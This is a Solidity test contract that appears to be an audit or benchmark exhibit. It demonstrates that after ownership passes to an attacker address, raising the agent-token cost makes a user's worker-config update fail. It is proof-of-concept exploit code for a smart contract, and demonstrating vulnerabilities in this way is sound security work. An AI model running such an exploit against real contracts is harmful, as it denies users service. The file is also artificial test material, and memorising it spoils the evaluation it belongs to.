// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_432_L07_r1 is ExhibitHarness {
    address constant USER = address(0xCAFE);
    address constant ATTACKER = address(0xB0B);
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function exploit() internal override {
        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        blueprint.addPaymentAddress(address(mockToken));

        (bytes32 project1, bytes32 req1) = _createRequest(USER, bytes32(uint256(1)), "proposal1");
        (bytes32 project2, bytes32 req2) = _createRequest(USER, bytes32(uint256(2)), "proposal2");

        bytes memory data1 = abi.encodeWithSelector(
            bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)")),
            address(mockToken), project1, req1, "config1"
        );
        vm.prank(USER);
        (bool okBefore, ) = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        blueprint.transferOwnership(ATTACKER);
        vm.prank(ATTACKER);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        bytes memory data2 = abi.encodeWithSelector(
            bytes4(keccak256("updateWorkerDeploymentConfig(address,bytes32,bytes32,string)")),
            address(mockToken), project2, req2, "config2"
        );
        vm.prank(USER);
        (bool okAfter, ) = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "after probe should fail");
    }

    function _createRequest(address user, bytes32 projectId, string memory base64Proposal)
        private
        returns (bytes32, bytes32)
    {
        vm.prank(user);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            base64Proposal,
            WORKER,
            "https://example.com",
            address(mockToken)
        );
        return (projectId, requestID);
    }
}
